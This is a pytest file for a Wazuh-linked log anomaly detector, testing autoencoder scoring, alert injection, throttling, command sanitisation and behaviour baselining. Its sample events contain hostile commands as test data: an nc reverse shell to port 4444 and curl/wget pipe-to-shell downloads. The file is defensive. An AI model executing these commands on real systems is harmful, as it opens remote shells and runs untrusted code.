"""Tests for the inference pipeline wiring (process_line + scoring)."""

import json
import socket
from pathlib import Path

import pytest
import torch

from src.baseline import BehaviourBaseline
from src.features import FEATURE_SCHEMA_VERSION, LogVectorizer
from src.injector import QUEUE_PREFIX, WazuhSocketInjector
from src.model import LogAutoencoder
from src.pipeline import (
    FeatureSchemaMismatch,
    ensure_schema_compatibility,
    process_line,
    reconstruction_details,
    reconstruction_error,
)
from src.sanitizer import ISOSanitizer

INPUT_DIM = 64
IDENTITY_MEAN = [0.0] * INPUT_DIM
IDENTITY_VAR = [1.0] * INPUT_DIM


def _sample_event_line() -> str:
    return json.dumps(
        {
            "agent": {"id": "007"},
            "data": {"command": "nc -e /bin/sh 8.8.8.8 4444", "process_name": "nc"},
        }
    )


def test_schema_guard_accepts_a_matching_model() -> None:
    ensure_schema_compatibility({"feature_schema_version": FEATURE_SCHEMA_VERSION})


def test_schema_guard_rejects_weights_from_another_layout() -> None:
    """A mismatched layout scores silently and meaninglessly, so refuse to run."""
    with pytest.raises(FeatureSchemaMismatch, match="schema v1"):
        ensure_schema_compatibility({"feature_schema_version": 1})


def test_schema_guard_rejects_a_config_predating_versioning() -> None:
    with pytest.raises(FeatureSchemaMismatch, match="no feature_schema_version"):
        ensure_schema_compatibility({"anomaly_threshold_tau": 0.07})


def test_reconstruction_error_returns_non_negative_float() -> None:
    torch.manual_seed(0)
    model = LogAutoencoder()
    model.eval()
    vector = LogVectorizer().extract_vector(json.loads(_sample_event_line()))
    error = reconstruction_error(model, vector, IDENTITY_MEAN, IDENTITY_VAR)
    assert isinstance(error, float)
    assert error >= 0.0


def test_reconstruction_details_per_dim_mean_equals_mse() -> None:
    torch.manual_seed(0)
    model = LogAutoencoder()
    model.eval()
    vector = LogVectorizer().extract_vector(json.loads(_sample_event_line()))
    mse, normalized, per_dim = reconstruction_details(
        model, vector, IDENTITY_MEAN, IDENTITY_VAR
    )
    assert per_dim.shape == (INPUT_DIM,)
    assert normalized.shape == (INPUT_DIM,)
    assert (per_dim >= 0.0).all()
    assert abs(float(per_dim.mean()) - mse) < 1e-6
    # Same scalar MSE as the thin wrapper.
    assert abs(reconstruction_error(model, vector, IDENTITY_MEAN, IDENTITY_VAR) - mse) < 1e-6


def test_process_line_alert_carries_severity_and_explanation(tmp_path: Path) -> None:
    socket_path = str(tmp_path / "queue")
    server = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    server.bind(socket_path)
    try:
        model = LogAutoencoder()
        model.eval()
        injector = WazuhSocketInjector(socket_path)
        # A small positive tau triggers an alert and yields a real severity ratio.
        process_line(
            _sample_event_line(),
            ISOSanitizer(),
            LogVectorizer(),
            model,
            injector,
            tau=1e-6,
            scaler_mean=IDENTITY_MEAN,
            scaler_var=IDENTITY_VAR,
            recent_alerts={},
            cooldown=1800.0,
        )
        alert = json.loads(
            server.recv(65536).decode("utf-8")[len(QUEUE_PREFIX):]
        )["anomaly_detector"]
        assert alert["severity"] > 1.0  # score is above tau
        assert isinstance(alert["top_features"], list) and alert["top_features"]
        assert {"feature", "message", "contribution_pct"} <= set(alert["top_features"][0])
    finally:
        server.close()


def test_process_line_injects_alert_when_above_threshold(tmp_path: Path) -> None:
    socket_path = str(tmp_path / "queue")
    server = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    server.bind(socket_path)
    try:
        model = LogAutoencoder()
        model.eval()
        injector = WazuhSocketInjector(socket_path)

        # tau = -1 forces every (non-negative) score to trigger an alert.
        result = process_line(
            _sample_event_line(),
            ISOSanitizer(),
            LogVectorizer(),
            model,
            injector,
            tau=-1.0,
            scaler_mean=IDENTITY_MEAN,
            scaler_var=IDENTITY_VAR,
            recent_alerts={},
            cooldown=1800.0,
        )
        assert result is not None

        raw = server.recv(65536).decode("utf-8")
        assert raw.startswith(QUEUE_PREFIX)
        alert = json.loads(raw[len(QUEUE_PREFIX):])["anomaly_detector"]
        assert alert["agent_id"] == "007"
        assert alert["process_name"] == "nc"
        # The command is enriched into the alert, already sanitized.
        assert alert["command"].startswith("nc -e /bin/sh")
        assert "8.8.8.8" not in alert["command"]
    finally:
        server.close()


def test_process_line_does_not_collide_distinct_commands(tmp_path: Path) -> None:
    """Two different anomalous commands (same agent/process) must both alert."""
    socket_path = str(tmp_path / "queue")
    server = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    server.bind(socket_path)
    server.settimeout(0.2)
    try:
        model = LogAutoencoder()
        model.eval()
        injector = WazuhSocketInjector(socket_path)
        recent: dict = {}

        def run(command: str) -> None:
            line = json.dumps(
                {"agent": {"id": "007"}, "data": {"command": command, "process_name": "bash"}}
            )
            process_line(
                line,
                ISOSanitizer(),
                LogVectorizer(),
                model,
                injector,
                tau=-1.0,
                scaler_mean=IDENTITY_MEAN,
                scaler_var=IDENTITY_VAR,
                recent_alerts=recent,
                cooldown=1800.0,
            )

        run("curl http://host-a/x.sh | bash")
        assert server.recv(65536)  # first command alerts
        run("wget http://host-b/y.sh | sh")  # different command, same agent/process
        assert server.recv(65536)  # must alert too — no signature collision
    finally:
        server.close()


def test_process_line_drops_corrupt_line() -> None:
    model = LogAutoencoder()
    model.eval()
    injector = WazuhSocketInjector("/nonexistent/socket")
    result = process_line(
        "{ not json",
        ISOSanitizer(),
        LogVectorizer(),
        model,
        injector,
        tau=0.0,
        scaler_mean=IDENTITY_MEAN,
        scaler_var=IDENTITY_VAR,
        recent_alerts={},
        cooldown=1800.0,
    )
    assert result is None


def test_process_line_throttles_repeated_signature(tmp_path: Path) -> None:
    """An identical recurring event must alert once, then be suppressed."""
    socket_path = str(tmp_path / "queue")
    server = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    server.bind(socket_path)
    server.settimeout(0.2)
    try:
        model = LogAutoencoder()
        model.eval()
        injector = WazuhSocketInjector(socket_path)
        recent: dict = {}

        def run() -> None:
            process_line(
                _sample_event_line(),
                ISOSanitizer(),
                LogVectorizer(),
                model,
                injector,
                tau=-1.0,
                scaler_mean=IDENTITY_MEAN,
                scaler_var=IDENTITY_VAR,
                recent_alerts=recent,
                cooldown=1800.0,
            )

        run()
        assert server.recv(65536)  # first occurrence alerts

        run()  # identical signature within cooldown -> suppressed
        try:
            server.recv(65536)
            assert False, "duplicate alert was not throttled"
        except socket.timeout:
            pass
    finally:
        server.close()


def test_process_line_drops_event_without_process_telemetry() -> None:
    """Wazuh internal events with no process/command telemetry are skipped."""
    model = LogAutoencoder()
    model.eval()
    injector = WazuhSocketInjector("/nonexistent/socket")
    noise = json.dumps({"agent": {"id": "000"}, "data": {"level": "3", "srcip": "8.8.8.8"}})
    result = process_line(
        noise,
        ISOSanitizer(),
        LogVectorizer(),
        model,
        injector,
        tau=-1.0,
        scaler_mean=IDENTITY_MEAN,
        scaler_var=IDENTITY_VAR,
        recent_alerts={},
        cooldown=1800.0,
    )
    assert result is None


def _timestamped_event_line(day: str) -> str:
    return json.dumps(
        {
            "timestamp": f"{day}T10:00:00.000+0000",
            "agent": {"id": "024"},
            "data": {"srcuser": "snap_daemon", "command": "/usr/bin/systemctl enable demo.service"},
        }
    )


def _run_line(line: str, injector: WazuhSocketInjector, baseline: BehaviourBaseline) -> None:
    model = LogAutoencoder()
    model.eval()
    process_line(
        line,
        ISOSanitizer(),
        LogVectorizer(),
        model,
        injector,
        tau=-1.0,
        scaler_mean=IDENTITY_MEAN,
        scaler_var=IDENTITY_VAR,
        recent_alerts={},
        cooldown=0.0,
        baseline=baseline,
    )


def test_established_behaviour_is_learnt_and_stops_alerting(tmp_path: Path) -> None:
    socket_path = str(tmp_path / "queue")
    server = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    server.bind(socket_path)
    server.setblocking(False)
    try:
        injector = WazuhSocketInjector(socket_path)
        baseline = BehaviourBaseline(min_days=3, min_count=3)
        for day in ("2026-12-01", "2026-12-02", "2026-12-03"):
            _run_line(_timestamped_event_line(day), injector, baseline)
        first = json.loads(server.recv(65536).decode("utf-8")[len(QUEUE_PREFIX):])
        assert first["anomaly_detector"]["behaviour_seen_days"] == 0
        while True:
            try:
                server.recv(65536)
            except BlockingIOError:
                break

        _run_line(_timestamped_event_line("2026-12-04"), injector, baseline)
        with pytest.raises(BlockingIOError):
            server.recv(65536)
        assert baseline.suppressed == 1
    finally:
        server.close()


def test_a_failing_baseline_never_stops_detection(tmp_path: Path) -> None:
    """A locked or corrupt store must degrade to plain alerting, not crash."""

    class _BrokenBaseline(BehaviourBaseline):
        def is_established(self, key, today):
            raise RuntimeError("database is locked")

    socket_path = str(tmp_path / "queue")
    server = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    server.bind(socket_path)
    try:
        _run_line(_timestamped_event_line("2026-12-01"), WazuhSocketInjector(socket_path), _BrokenBaseline())
        alert = json.loads(server.recv(65536).decode("utf-8")[len(QUEUE_PREFIX):])
        assert "behaviour_seen_days" not in alert["anomaly_detector"]
    finally:
        server.close()
